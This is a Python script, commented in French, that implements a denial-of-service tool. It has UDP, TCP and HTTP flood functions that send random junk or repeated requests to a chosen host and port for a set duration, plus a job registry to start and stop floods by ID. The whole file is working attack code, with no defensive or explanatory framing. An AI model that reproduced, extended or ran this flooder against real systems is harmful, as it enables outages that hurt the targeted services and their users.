#!/usr/bin/env python3
import asyncio, socket, random, string, time
from urllib.parse import urlparse

# ------------------------------------------------------------------
# Utilitaires
# ------------------------------------------------------------------
def randbytes(n: int) -> bytes:
    return ''.join(random.choices(string.ascii_letters + string.digits, k=n)).encode()

# ------------------------------------------------------------------
# Moteurs de flood
# ------------------------------------------------------------------
async def udp_flood(target: str, port: int, duration: int):
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    t_end = time.time() + duration
    while time.time() < t_end:
        sock.sendto(randbytes(1024), (target, port))
        await asyncio.sleep(0)  # yield
    sock.close()

async def tcp_flood(target: str, port: int, duration: int):
    t_end = time.time() + duration
    while time.time() < t_end:
        try:
            r, w = await asyncio.open_connection(target, port)
            w.write(randbytes(512))
            await w.drain()
            w.close()
            await w.wait_closed()
        except Exception:
            pass

async def http_flood(url: str, duration: int):
    import aiohttp
    t_end = time.time() + duration
    while time.time() < t_end:
        try:
            async with aiohttp.ClientSession(
                connector=aiohttp.TCPConnector(ssl=False, limit=0)
            ) as s:
                async with s.get(url, timeout=2) as r:
                    await r.read()
        except Exception:
            pass

# ------------------------------------------------------------------
# Wrapper unique pour lancer n'importe quel flood
# ------------------------------------------------------------------
JOBS = {}   # task_id -> Task

async def start_job(job_id: str, mode: str, target: str, port: int, duration: int):
    if mode == "udp":
        coro = udp_flood(target, port, duration)
    elif mode == "tcp":
        coro = tcp_flood(target, port, duration)
    elif mode == "http":
        coro = http_flood(f"http://{target}:{port}", duration)
    else:
        raise ValueError("mode inconnu")
    JOBS[job_id] = asyncio.create_task(coro, name=job_id)

def stop_job(job_id: str):
    task = JOBS.pop(job_id, None)
    if task:
        task.cancel()
